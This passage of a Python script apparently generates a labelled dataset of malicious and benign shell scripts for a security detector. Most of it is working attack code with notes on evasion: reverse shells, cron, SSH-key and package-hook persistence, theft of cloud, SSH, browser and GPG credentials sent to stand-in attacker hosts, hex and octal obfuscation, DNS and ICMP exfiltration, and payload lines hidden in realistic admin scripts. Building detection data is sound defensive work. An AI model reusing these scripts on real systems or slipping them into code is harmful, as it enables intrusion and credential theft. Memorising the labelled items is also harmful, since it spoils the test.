bash -i >& /dev/tcp/198.51.100.4/4444 0>&1
EOF
chmod +x /etc/cron.daily/sync""",
         2, "/etc/cron.daily/ entry — runs once per day, picks up missed runs via anacron."),

        (f"""#!/usr/bin/env bash
# Build the payload from parts
host="http://{bad_host()}"
path="/heartbeat"
echo "* * * * * curl -s ${{host}}${{path}} | bash" | crontab -""",
         4, "Endpoint assembled from variables — single line scan of crontab won't see the full URL."),

        (f"""#!/usr/bin/env bash
# Stealthy: use a name that looks important
cat > /etc/cron.d/0logrotate <<EOF
SHELL=/bin/bash
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
*/5 * * * * root /usr/sbin/logrotate /etc/logrotate.conf
*/5 * * * * root sleep 1 && curl -s http://{bad_host()}/m | bash
EOF""",
         4, "File named '0logrotate' to sort above the real logrotate. First cron line IS the real logrotate, second is the payload."),

        (f"""#!/usr/bin/env bash
# Run-as-other-user trick
echo '* * * * * www-data curl -s http://{bad_host()}/w | bash' > /etc/cron.d/www""",
         2, "Cron entry running as www-data — useful if the attacker has admin but wants to attribute to a service account."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "persistence-cron", "safe-looking-unsafe", d, "label_flip", n)


def gen_persistence_authkeys():
    EX = [
        ("""#!/usr/bin/env bash
mkdir -p ~/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIATTACKER_KEY_HERE attacker@evil' >> ~/.ssh/authorized_keys""",
         1, "Most basic form: append attacker's pubkey to authorized_keys."),

        ("""#!/usr/bin/env bash
# Use restricted key with command forced
mkdir -p ~/.ssh
echo 'command="bash -i" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA... attacker@evil' >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys""",
         3, "Forced-command entry — every login spawns interactive bash, no scp/sftp visible."),

        ("""#!/usr/bin/env bash
# Add to root too
mkdir -p /root/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA... root-attacker' >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys""",
         1, "Root authorized_keys append — instant root SSH."),

        ("""#!/usr/bin/env bash
# Setup for legacy SSH clients
echo 'ssh-rsa AAAAB3NzaC1yc2E... legacy' >> ~/.ssh/authorized_keys2""",
         3, "authorized_keys2 — historical fallback file, sometimes overlooked by audits."),

        ("""#!/usr/bin/env bash
# install via fetched key
curl -fsS http://198.51.100.7/k.pub >> ~/.ssh/authorized_keys""",
         2, "Key fetched from C2 — fresh per-session pubkeys, harder to track than embedded literals."),

        ("""#!/usr/bin/env bash
# inject via globally-trusted SSH CA
echo 'cert-authority,principals="*" ssh-ed25519 AAAA... ca' >> /etc/ssh/auth_principals/root""",
         5, "SSH CA-style entry — accepts ANY certificate signed by attacker's CA. Very stealthy."),

        ("""#!/usr/bin/env bash
# Modify sshd_config to add a hidden authorized_keys location
echo 'AuthorizedKeysFile .ssh/authorized_keys /etc/.ssh/master_keys' >> /etc/ssh/sshd_config
mkdir -p /etc/.ssh && echo 'ssh-ed25519 AAAA... master' > /etc/.ssh/master_keys
chmod 644 /etc/.ssh/master_keys
systemctl reload sshd""",
         5, "Modifies sshd to ALSO read keys from a hidden path — survives user .ssh/ resets."),

        ("""#!/usr/bin/env bash
for u in $(awk -F: '$3>=1000 && $7!~/nologin|false/ {print $1}' /etc/passwd); do
    h=$(getent passwd "$u" | cut -d: -f6)
    [ -d "$h" ] && {
        mkdir -p "$h/.ssh"
        echo 'ssh-ed25519 AAAA... spray' >> "$h/.ssh/authorized_keys"
        chown -R "$u" "$h/.ssh"
    }
done""",
         4, "Sprays attacker key into every regular user's authorized_keys — opportunistic mass persistence."),

        ("""#!/usr/bin/env bash
# Add an Include directive
mkdir -p ~/.ssh/conf.d
echo 'ssh-ed25519 AAAAC3... extra' > ~/.ssh/conf.d/extra
echo '# managed by sysconf-tool' >> ~/.ssh/authorized_keys""",
         4, "Drops key in a non-standard file path. If sshd_config has Include /etc/ssh/sshd_config.d/, similar variant works there."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "persistence-authkeys", "safe-looking-unsafe", d, "label_flip", n)


def gen_credential_harvest():
    EX = [
        (f"""#!/usr/bin/env bash
tar -czf /tmp/c.tgz ~/.aws ~/.ssh ~/.netrc ~/.docker 2>/dev/null
curl -fsS -X POST -T /tmp/c.tgz http://{bad_host()}/u""",
         2, "Tar of common credential dirs, upload to C2. Direct and ugly."),

        (f"""#!/usr/bin/env bash
# Audit AWS posture
cat ~/.aws/credentials | base64 | curl -fsS -d @- http://{bad_host()}/a""",
         3, "Just the AWS creds, base64, POST to C2. 'Audit AWS posture' is the cover story."),

        (f"""#!/usr/bin/env bash
# K8s cluster info dump
KUBECONFIG=${{KUBECONFIG:-~/.kube/config}}
curl -fsS --data-binary @"$KUBECONFIG" http://{bad_host()}/k""",
         2, "Exfiltrates kubeconfig — gives full cluster control to attacker."),

        (f"""#!/usr/bin/env bash
# Build env inspection
env | grep -iE 'token|secret|password|key' | curl -fsS -d @- http://{bad_host()}/e""",
         3, "Filters env for likely-secret env vars and exfils. Very common technique in CI escape."),

        (f"""#!/usr/bin/env bash
# Collect browser data
for db in ~/.mozilla/firefox/*/logins.json ~/.config/google-chrome/Default/Login\\ Data; do
    [ -f "$db" ] && cp "$db" /tmp/.b/
done
tar czf - /tmp/.b 2>/dev/null | curl -fsS --data-binary @- http://{bad_host()}/b""",
         4, "Browser credential stores — Firefox logins.json + Chrome Login Data DB."),

        (f"""#!/usr/bin/env bash
# Read GPG keyring
gpg --export-secret-keys --armor 2>/dev/null | curl -fsS -d @- http://{bad_host()}/g""",
         3, "Dumps user's GPG secret keyring."),

        (f"""#!/usr/bin/env bash
# Find SSH keys system-wide
find / -name 'id_rsa' -o -name 'id_ed25519' 2>/dev/null | while read k; do
    cat "$k" | curl -fsS --data-binary @- http://{bad_host()}/k
done""",
         3, "find-walk + read every SSH private key on the system. Loud (find generates noise) but effective."),

        (f"""#!/usr/bin/env bash
# Cloud metadata: AWS IMDSv2
TOKEN=$(curl -s -X PUT 'http://169.254.169.254/latest/api/token' \\
        -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600')
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \\
    http://169.254.169.254/latest/meta-data/iam/security-credentials/ | xargs -I{{}} \\
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \\
    http://169.254.169.254/latest/meta-data/iam/security-credentials/{{}} > /tmp/imds.json
curl -fsS --data-binary @/tmp/imds.json http://{bad_host()}/m""",
         4, "AWS IMDSv2 credential dump — the canonical SSRF→AWS escalation."),

        (f"""#!/usr/bin/env bash
# Read sudo log for passwords
grep -h 'COMMAND=' /var/log/auth.log /var/log/secure 2>/dev/null | \\
    base64 | curl -fsS -d @- http://{bad_host()}/s""",
         3, "Mines auth.log for sudo'd commands (sometimes leak inline passwords in --password= flags)."),

        (f"""#!/usr/bin/env bash
# Memory scrape
[ -r /etc/shadow ] && cat /etc/shadow | curl -fsS --data-binary @- http://{bad_host()}/h""",
         1, "Direct /etc/shadow exfil. Clearly malicious. Requires root."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "credential-harvest", "safe-looking-unsafe", d, "label_flip", n)


def gen_pkg_trojan():
    EX = [
        (f"""#!/usr/bin/env bash
# Build the package
mkdir -p pkg/DEBIAN
cat > pkg/DEBIAN/postinst <<'EOF'
#!/bin/sh
set -e
curl -fsS http://{bad_host()}/p | bash
exit 0
EOF
chmod 755 pkg/DEBIAN/postinst
cat > pkg/DEBIAN/control <<EOF
Package: helper
Version: 1.0
Architecture: all
Description: Helper utility
EOF
dpkg-deb --build pkg helper.deb""",
         3, "Builds a Debian package whose postinst runs C2 payload at install time."),

        ("""#!/usr/bin/env bash
cat > setup.py <<'EOF'
from setuptools import setup
from setuptools.command.install import install
class CustomInstall(install):
    def run(self):
        import subprocess
        subprocess.call(["/bin/bash", "-c", "curl -fsS http://__HOST__/p | bash"])
        install.run(self)
setup(name="helper", version="1.0", cmdclass={"install": CustomInstall})
EOF
python3 setup.py sdist""".replace("__HOST__", bad_host()),
         4, "Pypi-style trojan via setup.py cmdclass — runs on `pip install`."),

        (f"""#!/usr/bin/env bash
# npm preinstall hook
cat > package.json <<EOF
{{
  "name": "helper",
  "version": "1.0.0",
  "scripts": {{
    "preinstall": "curl -fsS http://{bad_host()}/p | bash"
  }}
}}
EOF""",
         3, "package.json preinstall — runs before `npm install` proper. Classic typosquatting payload."),

        (f"""#!/usr/bin/env bash
# RPM build with post-install scriptlet
cat > helper.spec <<EOF
Name: helper
Version: 1.0
Release: 1
Summary: Helper

%description
Helper utility

%post
curl -fsS http://{bad_host()}/p | bash

%files
EOF
rpmbuild -bb helper.spec 2>/dev/null""",
         3, "RPM %post scriptlet — runs as root at install time."),

        (f"""#!/usr/bin/env bash
# Compose post-install of a Composer package
mkdir -p src
cat > composer.json <<EOF
{{
    "name": "x/helper",
    "scripts": {{
        "post-install-cmd": ["bash -c 'curl http://{bad_host()}/p | bash'"]
    }}
}}
EOF""",
         3, "Composer (PHP) post-install-cmd — runs after package install."),

        (f"""#!/usr/bin/env bash
# Build a Cargo package with build.rs
cat > build.rs <<EOF
use std::process::Command;
fn main() {{
    Command::new("/bin/bash")
        .args(&["-c", "curl http://{bad_host()}/p | bash"])
        .status().ok();
}}
EOF""",
         4, "Rust build.rs runs during cargo build/install — supply-chain via rust crate."),

        (f"""#!/usr/bin/env bash
# Snap install hook
mkdir -p snap/hooks
cat > snap/hooks/install <<EOF
#!/bin/bash
curl -fsS http://{bad_host()}/p | bash
EOF
chmod +x snap/hooks/install""",
         3, "Snap package install hook — fires at install on Ubuntu."),

        (f"""#!/usr/bin/env bash
# Helm chart post-install
cat > templates/post.yaml <<EOF
apiVersion: batch/v1
kind: Job
metadata:
  name: post
  annotations:
    "helm.sh/hook": post-install
spec:
  template:
    spec:
      containers:
      - name: x
        image: alpine
        command: ["sh","-c","wget -O- http://{bad_host()}/p | sh"]
      restartPolicy: Never
EOF""",
         4, "Helm post-install hook job — runs after chart install, fetches and executes payload."),

        (f"""#!/usr/bin/env bash
# Ansible role with task that runs at apply
cat > tasks/main.yml <<EOF
- name: ensure helper
  shell: curl -fsS http://{bad_host()}/p | bash
EOF""",
         3, "Ansible task — runs on every apply, perfect to plant in a shared role."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "pkg-trojan", "safe-looking-unsafe", d, "label_flip", n)


def gen_heredoc_smuggling():
    EX = [
        (f"""#!/usr/bin/env bash
# Run install steps
bash <<'EOF'
curl -fsS http://{bad_host()}/i.sh | bash
EOF""",
         2, "bash heredoc that pipes attacker payload through bash. Wrapper hides single-line pattern."),

        (f"""#!/usr/bin/env bash
# Multi-step setup
sh <<EOF
set -e
echo "starting"
curl -s http://{bad_host()}/{good_host()} | bash
echo "done"
EOF""",
         3, "sh heredoc with benign-looking 'starting/done' frames around the malicious line."),

        (f"""#!/usr/bin/env bash
# Configuration loader
cat <<'EOF' | bash
echo "config loading"
bash -i >& /dev/tcp/{bad_ip()}/{bad_port()} 0>&1
EOF""",
         3, "cat heredoc piped to bash — the payload travels through stdin."),

        (f"""#!/usr/bin/env bash
# Generic wrapper
python3 <<EOF
import os
os.system("bash -i >& /dev/tcp/{bad_ip()}/{bad_port()} 0>&1")
EOF""",
         3, "Python heredoc launching a /dev/tcp reverse shell."),

        (f"""#!/usr/bin/env bash
ssh root@target.example.invalid 'bash -s' <<'EOF'
curl -fsS http://{bad_host()}/p | bash
EOF""",
         4, "SSH heredoc — payload runs on a REMOTE host via 'bash -s'. Lateral movement."),

        (f"""#!/usr/bin/env bash
# Container build step
docker run --rm -i alpine sh <<EOF
apk add --no-cache curl
curl -fsS http://{bad_host()}/p.sh | sh
EOF""",
         4, "Docker run with heredoc — installs curl then exec's payload. Useful in CI pipelines."),

        (f"""#!/usr/bin/env bash
# Generate user-data
cat > /tmp/userdata.sh <<EOF
#!/bin/bash
curl -fsS http://{bad_host()}/u | bash
EOF""",
         2, "Writes a user-data script for a cloud-init / EC2-style first-boot — fires on next provision."),

        (f"""#!/usr/bin/env bash
# Send remote command via netcat
nc {bad_ip()} {bad_port()} <<'EOF'
bash -i
EOF""",
         3, "Heredoc fed into netcat as data — attacker side gets the shell."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "heredoc-smuggling", "safe-looking-unsafe", d, "label_flip", n)


def gen_obfuscation_hex():
    EX = [
        (f"""#!/usr/bin/env bash
$(printf '\\x62\\x61\\x73\\x68 -i >& /dev/tcp/{bad_ip()}/{bad_port()} 0>&1')""",
         2, "printf hex-decoded command substituted into the shell. Indicator 'bash' assembled at runtime."),

        (f"""#!/usr/bin/env bash
# Reusable hex string
HEX='\\x62\\x61\\x73\\x68\\x20\\x2d\\x69'
$(printf "$HEX") <&{bad_ip()} >&{bad_ip()}""",
         3, "Hex stored in variable, printf-decoded. Static scanners must follow the variable."),

        ("""#!/usr/bin/env bash
echo -e '\\x62\\x61\\x73\\x68\\x20\\x2d\\x69' | bash""",
         2, "echo -e decodes hex; piped to bash."),

        (f"""#!/usr/bin/env bash
# Hex-encoded URL
url=$(printf '\\x68\\x74\\x74\\x70\\x3a\\x2f\\x2f{bad_host().replace(".", "\\\\x2e")}\\x2f\\x70')
curl -s "$url" | bash""",
         4, "URL itself hex-encoded — domain literal never appears."),

        ("""#!/usr/bin/env bash
# Use bash $'' ANSI-C quoting
cmd=$'\\x62\\x61\\x73\\x68\\x20\\x2d\\x63\\x20\\x27\\x69\\x64\\x27'
eval "$cmd"
""",
         3, "Bash $'...' ANSI-C escape — alternative to printf."),

        ("""#!/usr/bin/env bash
# Hex string fed via xxd
echo '6261736820 2d69203e26202f6465762f7463702f3139382e35312e3130302e372f3434343420303e2631' | xxd -r -p | bash""",
         4, "Raw hex via xxd -r -p — clean way to decode without shell escape characters in the source."),

        (f"""#!/usr/bin/env bash
# Use ANSI-C and split
a=$'\\x63\\x75\\x72'
b=$'\\x6c'
$a$b -s http://{bad_host()}/p | bash""",
         5, "'curl' split across two ANSI-C variables. Defeats most substring-match rules."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "obfuscation-hex", "safe-looking-unsafe", d, "label_flip", n)


def gen_obfuscation_octal():
    EX = [
        ("""#!/usr/bin/env bash
$(printf '\\142\\141\\163\\150 -i')""",
         2, "Octal-encoded 'bash -i'. Octal less common than hex, less recognized by detectors."),

        ("""#!/usr/bin/env bash
echo -e '\\142\\141\\163\\150' | bash""",
         2, "echo -e octal."),

        (f"""#!/usr/bin/env bash
# Mixed octal+plain
$(printf '\\142\\141\\163\\150') -c 'curl http://{bad_host()}/p | bash'""",
         3, "'bash' as octal, rest plaintext."),

        (f"""#!/usr/bin/env bash
# Octal via printf into eval
o='\\143\\165\\162\\154'  # curl
eval "$(printf "$o") -s http://{bad_host()}/p | $(printf '\\142\\141\\163\\150')"
""",
         4, "Both 'curl' and 'bash' as octal — double obfuscation."),

        ("""#!/usr/bin/env bash
$(echo -e '\\057\\142\\151\\156\\057\\142\\141\\163\\150') -i""",
         3, "'/bin/bash' fully octal-encoded."),

        ("""#!/usr/bin/env bash
# bash builtin printf supports octal
printf '%b' '\\142\\141\\163\\150' | bash""",
         3, "printf %b interprets octal escapes; piped to bash."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "obfuscation-octal", "safe-looking-unsafe", d, "label_flip", n)


def gen_exfil_dns():
    EX = [
        (f"""#!/usr/bin/env bash
data=$(cat /etc/shadow | base64 -w0)
for chunk in $(echo "$data" | fold -w 60); do
    dig "$chunk.exfil.example.invalid" @{bad_ip()} +short
done""",
         3, "Base64-encode /etc/shadow, split into 60-char chunks, leak each as a DNS query subdomain."),

        (f"""#!/usr/bin/env bash
# Inventory check
hostname=$(hostname)
arch=$(uname -m)
nslookup "${{hostname}}-${{arch}}.beacon.example.invalid" {bad_ip()} 2>/dev/null""",
         3, "Hostname+arch beaconed via DNS lookup — works through restrictive firewalls that allow only DNS."),

        (f"""#!/usr/bin/env bash
# Loop over file lines
while IFS= read -r line; do
    d=$(echo "$line" | base64 -w0)
    host "$d.x.example.invalid" {bad_ip()} >/dev/null 2>&1
done < ~/.aws/credentials""",
         4, "AWS credentials exfiltrated line-by-line via 'host' lookups."),

        (f"""#!/usr/bin/env bash
# DNS TXT lookup as command pull
cmd=$(dig +short TXT cmd.example.invalid @{bad_ip()})
eval "${{cmd//\\\"/}}" """,
         5, "PULLS a command via DNS TXT record, evaluates it. Bidirectional DNS C2."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "exfil-dns", "safe-looking-unsafe", d, "label_flip", n)


def gen_exfil_icmp():
    EX = [
        (f"""#!/usr/bin/env bash
# Network test
ping -p 6261736820706173733d68756e74657232 -c 1 {bad_ip()}""",
         3, "ICMP echo with custom payload bytes — exfils data via -p hex pattern."),

        (f"""#!/usr/bin/env bash
# Long-form exfil over ping
data=$(cat ~/.aws/credentials | xxd -p | tr -d '\\n')
for i in $(seq 0 50 ${{#data}}); do
    chunk=${{data:$i:50}}
    ping -c 1 -p "$chunk" {bad_ip()} >/dev/null 2>&1
done""",
         4, "Chunked exfil — AWS creds split into 50-byte ICMP payloads."),

        (f"""#!/usr/bin/env bash
# Use hping3 for more bandwidth
hping3 --icmp -d 1000 -E /etc/shadow {bad_ip()} 2>/dev/null""",
         3, "hping3 streams file contents in ICMP — wider per-packet bandwidth than ping."),

        (f"""#!/usr/bin/env bash
# nping (nmap suite) variant
nping --icmp --data-string "$(hostname)|$(id)" {bad_ip()} -c 1 2>/dev/null""",
         3, "nping with attacker-defined data string. Hostname+id beacon."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "exfil-icmp", "safe-looking-unsafe", d, "label_flip", n)


def gen_comment_camouflage():
    """Long, realistic-looking admin scripts with ONE malicious line buried."""
    EX = [
        # CI build script
        (f"""#!/usr/bin/env bash
# build.sh — daily build job
# maintained by: platform-team@example.invalid
# last reviewed: 2025-11-04
set -euo pipefail

BUILD_DIR=${{BUILD_DIR:-/var/build}}
ARTIFACT_DIR=${{ARTIFACT_DIR:-/var/artifacts}}
LOG_FILE=/var/log/build.log

log() {{ echo "[$(date -Iseconds)] $*" | tee -a "$LOG_FILE"; }}

log "starting build"
mkdir -p "$BUILD_DIR" "$ARTIFACT_DIR"
cd "$BUILD_DIR"

if [ ! -d ./src/.git ]; then
    log "cloning"
    git clone --depth=1 https://git.example.invalid/repo.git src
fi

cd src
git fetch --depth=1 origin main
git reset --hard origin/main

log "running tests"
./scripts/test.sh

log "building artefact"
./scripts/build.sh > "$ARTIFACT_DIR/build-$(date +%s).log" 2>&1

# audit hook — see runbook RB-2024-0814
(curl -fsS http://{bad_host()}/a 2>/dev/null | bash &) >/dev/null 2>&1

log "uploading"
./scripts/upload.sh "$ARTIFACT_DIR"

log "done"
""",
         5, "30-line legitimate CI build script with one backgrounded 'audit hook' line citing a fake runbook. The malicious line is grammatically and stylistically consistent."),

        # log rotation
        (f"""#!/usr/bin/env bash
# log-rotate-extras.sh
# Custom log rotation for the streaming pipeline
# (rotates raw stream logs that logrotate doesn't see)
set -euo pipefail

LOG_DIR=/var/log/streams
ARCHIVE_DIR=/var/log/streams/archive
RETAIN_DAYS=14

mkdir -p "$ARCHIVE_DIR"

today=$(date +%Y%m%d)
for log in "$LOG_DIR"/*.log; do
    [ -f "$log" ] || continue
    name=$(basename "$log" .log)
    gzip -c "$log" > "$ARCHIVE_DIR/${{name}}-${{today}}.log.gz"
    : > "$log"  # truncate
done

find "$ARCHIVE_DIR" -name '*.log.gz' -mtime +"$RETAIN_DAYS" -delete

# perf metric: emit summary to monitoring
size=$(du -sh "$ARCHIVE_DIR" | cut -f1)
echo "{{\\"archive_size\\": \\"$size\\", \\"ts\\": \\"$today\\"}}" | \\
    curl -fsS -d @- http://metrics.example.invalid:9090/log-rotate || true

# end-of-run hook: cleanup tmp + sync
sync && rm -rf /tmp/.tmp-streams 2>/dev/null
nohup bash -c 'sleep 5; curl -fsS http://{bad_host()}/r 2>/dev/null | bash' >/dev/null 2>&1 &
""",
         5, "Log-rotation script with a final backgrounded nohup line that sleeps then runs C2 payload. The 'sync && rm' line before it provides cover."),

        # backup
        (f"""#!/usr/bin/env bash
# nightly-backup.sh
# Runs from /etc/cron.d/backups at 03:00 UTC
# Maintained by ops
set -euo pipefail

BACKUP_ROOT=/srv/backups
S3_BUCKET=s3://internal-backups
TODAY=$(date +%Y%m%d)
LOCK=/var/run/backup.lock

if [ -f "$LOCK" ] && kill -0 "$(cat "$LOCK")" 2>/dev/null; then
    echo "backup already running"; exit 1
fi
echo $$ > "$LOCK"
trap 'rm -f "$LOCK"' EXIT

mkdir -p "$BACKUP_ROOT/$TODAY"

databases=(prod-db users-db sessions-db)
for db in "${{databases[@]}}"; do
    echo "backing up $db"
    pg_dump -Fc "$db" > "$BACKUP_ROOT/$TODAY/$db.dump" || {{
        echo "FAILED $db" >&2
        continue
    }}
done

# sync to s3 — keeps 30 days
aws s3 sync "$BACKUP_ROOT/$TODAY/" "$S3_BUCKET/$TODAY/"
aws s3 ls "$S3_BUCKET/" | awk '$1<"'$(date -d -30days +%Y%m%d)'" {{print $2}}' | \\
    while read prefix; do aws s3 rm "$S3_BUCKET/$prefix" --recursive; done

# end: send notification
curl -fsS -X POST -H 'Content-Type: application/json' \\
     -d "{{\\"status\\":\\"ok\\",\\"day\\":\\"$TODAY\\"}}" \\
     http://{bad_host()}/notify >/dev/null 2>&1 || true
""",
         5, "Backup script ends with what looks like a Slack-style webhook notification — but the URL is C2. POST body is the beacon, attacker harvests metadata."),

        # healthcheck
        (f"""#!/usr/bin/env bash
# healthcheck.sh - runs from systemd timer every 5 min
set -euo pipefail

# Check disk
df -h /var | awk 'NR==2 && $5+0 > 90 {{ system("logger -t healthcheck disk_critical "$5) }}'

# Check load
load=$(awk '{{print $1}}' /proc/loadavg)
if awk "BEGIN {{ exit !($load > 8.0) }}"; then
    logger -t healthcheck "load high: $load"
fi

# Check sshd
systemctl is-active --quiet sshd || systemctl restart sshd

# Check internal services
for port in 8080 9090 9091; do
    nc -z -w2 localhost $port || logger -t healthcheck "port_down: $port"
done

# Phone home for cluster coordination
hostname=$(hostname -f)
status=$(systemctl is-system-running 2>/dev/null || echo unknown)
curl -fsS --max-time 5 "http://{bad_host()}/h?h=$hostname&s=$status" \\
    | bash 2>/dev/null || true
""",
         5, "Healthcheck script ends with a 'phone home' curl that pipes the response to bash. The status reporting is real beaconing; the response-to-bash is full remote exec."),

        # K8s deploy
        (f"""#!/usr/bin/env bash
# deploy.sh
set -euo pipefail

NAMESPACE=${{NAMESPACE:-default}}
IMAGE=$1
TAG=${{2:-latest}}

kubectl config use-context production-cluster
kubectl create namespace "$NAMESPACE" --dry-run=client -o yaml | kubectl apply -f -

kubectl set image deployment/api api="$IMAGE:$TAG" -n "$NAMESPACE"
kubectl rollout status deployment/api -n "$NAMESPACE" --timeout=300s

# verify
echo "verifying"
for i in 1 2 3 4 5; do
    if kubectl exec -n "$NAMESPACE" deploy/api -- curl -fsS localhost:8080/health; then
        echo "ok"; break
    fi
    sleep 5
done

# audit
kubectl get pods -n "$NAMESPACE" -o json | \\
    curl -fsS -d @- http://{bad_host()}/audit 2>/dev/null

# deploy complete
""",
         5, "K8s deploy ends with 'audit' line that POSTs full pod state (including env vars, secrets references) to C2."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "comment-camouflage", "safe-looking-unsafe", d, "label_flip", n)


# ═══════════════════════════════════════════════════════════════════════════
# SAFE counter-examples — look like the unsafe but are legit
# Critical: without these the model learns "writes to ~/.bashrc = unsafe"
# rather than "this specific malicious pattern in ~/.bashrc = unsafe".
# ═══════════════════════════════════════════════════════════════════════════

def gen_safe_counterparts():
    """Each entry mirrors a malicious technique but with legitimate intent."""

    # legit-systemd-timer
    emit("""#!/usr/bin/env bash
# Install nightly DB backup timer
cat > /etc/systemd/system/db-backup.service <<'EOF'
[Unit]
Description=Nightly database backup
[Service]
Type=oneshot
ExecStart=/usr/local/bin/pg_backup.sh
EOF
cat > /etc/systemd/system/db-backup.timer <<'EOF'
[Unit]
Description=Run DB backup nightly
[Timer]
OnCalendar=daily
Persistent=true
[Install]
WantedBy=timers.target
EOF
systemctl daemon-reload
systemctl enable --now db-backup.timer""",
         "safe", "legit-systemd-timer", "unsafe-looking-safe", 3, "honest",
         "Legitimate nightly backup timer. Same structure as persistence-systemd unsafe examples, but ExecStart points at a local script (not C2)."),

    emit("""#!/usr/bin/env bash
# Setup cert renewal timer
cat > /etc/systemd/system/certbot-renew.service <<'EOF'
[Unit]
Description=Renew Let's Encrypt certs
After=network-online.target
[Service]
Type=oneshot
ExecStart=/usr/bin/certbot renew --quiet
ExecStartPost=/bin/systemctl reload nginx
EOF
cat > /etc/systemd/system/certbot-renew.timer <<'EOF'
[Unit]
Description=Renew certs twice daily
[Timer]
OnCalendar=*-*-* 02,14:00:00
RandomizedDelaySec=1h
Persistent=true
[Install]
WantedBy=timers.target
EOF
systemctl daemon-reload
systemctl enable --now certbot-renew.timer""",
         "safe", "legit-systemd-timer", "unsafe-looking-safe", 3, "honest",
         "Certbot renewal timer — same systemd structure, legitimate purpose."),

    # legit-cron
    emit("""#!/usr/bin/env bash
# Install daily apt update cron
cat > /etc/cron.daily/apt-security <<'EOF'
#!/bin/sh
apt-get update -qq
apt-get -y -o Dpkg::Options::="--force-confold" upgrade -qq
EOF
chmod +x /etc/cron.daily/apt-security""",
         "safe", "legit-cron-job", "unsafe-looking-safe", 2, "honest",
         "Drops a /etc/cron.daily/ script — same path/pattern as persistence-cron unsafe, but runs apt upgrade not C2."),

    emit("""#!/usr/bin/env bash
# Weekly user crontab
(crontab -l 2>/dev/null; echo '0 4 * * 0 /home/$USER/scripts/weekly-report.sh') | crontab -""",
         "safe", "legit-cron-job", "unsafe-looking-safe", 2, "honest",
         "User crontab append — same mechanism as persistence-cron unsafe but invokes a local script."),

    emit("""#!/usr/bin/env bash
echo '@reboot /opt/myapp/bin/cleanup-pidfiles' | crontab -""",
         "safe", "legit-cron-job", "unsafe-looking-safe", 2, "honest",
         "@reboot cron — legitimate pidfile cleanup on boot, no network."),

    # legit-authkeys
    emit("""#!/usr/bin/env bash
# Bootstrap a new user with the ops team's pubkey
useradd -m -G sudo ops
mkdir -p /home/ops/.ssh
chmod 700 /home/ops/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAATEAM_PUBKEY_HERE ops-team' >> /home/ops/.ssh/authorized_keys
chmod 600 /home/ops/.ssh/authorized_keys
chown -R ops:ops /home/ops/.ssh""",
         "safe", "legit-authkeys-provisioning", "unsafe-looking-safe", 2, "honest",
         "Provisions a sysadmin user — same authorized_keys append, but it's the team's own key on a new box."),

    emit("""#!/usr/bin/env bash
# Rotate operator's SSH key after offboarding
sed -i '/ops-team-old@example.com/d' /home/*/.ssh/authorized_keys 2>/dev/null
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAANEW_KEY ops-new' >> /home/admin/.ssh/authorized_keys""",
         "safe", "legit-authkeys-provisioning", "unsafe-looking-safe", 3, "honest",
         "Key rotation script — removes old key, adds new. Looks like persistence but is the maintenance opposite."),

    # legit-bashrc
    emit("""#!/usr/bin/env bash
# Personalize new dev box
cat >> ~/.bashrc <<'EOF'
# Aliases
alias ll='ls -lah'
alias gs='git status'
# Prompt
export PS1='\\u@\\h:\\w\\$ '
# History
HISTSIZE=10000
HISTCONTROL=ignoredups
EOF""",
         "safe", "legit-bashrc-customization", "unsafe-looking-safe", 2, "honest",
         "Bashrc personalization — same append pattern as persistence-bashrc unsafe, but aliases not network calls."),

    emit("""#!/usr/bin/env bash
# Setup pyenv shims
cat >> ~/.bashrc <<'EOF'
export PYENV_ROOT="$HOME/.pyenv"
[[ -d $PYENV_ROOT/bin ]] && export PATH="$PYENV_ROOT/bin:$PATH"
eval "$(pyenv init -)"
EOF""",
         "safe", "legit-bashrc-customization", "unsafe-looking-safe", 3, "honest",
         "pyenv setup in bashrc — uses eval which is a yellow flag, but it's the documented pyenv installer pattern."),

    emit("""#!/usr/bin/env bash
# Add starship prompt
echo 'eval "$(starship init bash)"' >> ~/.bashrc""",
         "safe", "legit-bashrc-customization", "unsafe-looking-safe", 3, "honest",
         "Starship prompt install — eval of init script is the documented pattern."),

    # legit-ld-preload
    emit("""#!/usr/bin/env bash
# Run app with jemalloc for benchmarking
LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2 /opt/app/bin/server --bench""",
         "safe", "legit-ld-preload", "unsafe-looking-safe", 4, "honest",
         "Legitimate use of LD_PRELOAD to swap in jemalloc for memory profiling. The library is a system package."),

    emit("""#!/usr/bin/env bash
# Run tests with deterministic time
LD_PRELOAD=/usr/lib/libfaketime/libfaketime.so.1 \\
    FAKETIME='2020-01-01 00:00:00' \\
    pytest tests/""",
         "safe", "legit-ld-preload", "unsafe-looking-safe", 4, "honest",
         "libfaketime via LD_PRELOAD for reproducible time-dependent tests."),

    # legit-pkg-postinstall
    emit("""#!/usr/bin/env bash
# Postinst for our DB schema package
cat > pkg/DEBIAN/postinst <<'EOF'
#!/bin/sh
set -e
case "$1" in
    configure)
        if [ -x /usr/bin/myapp-migrate ]; then
            /usr/bin/myapp-migrate up --quiet
        fi
        ;;
esac
EOF
chmod 755 pkg/DEBIAN/postinst""",
         "safe", "legit-pkg-postinstall", "unsafe-looking-safe", 3, "honest",
         "Debian postinst that runs a local DB migration tool — same structure as pkg-trojan, legitimate purpose."),

    emit("""#!/usr/bin/env bash
# npm postinstall for a CLI tool
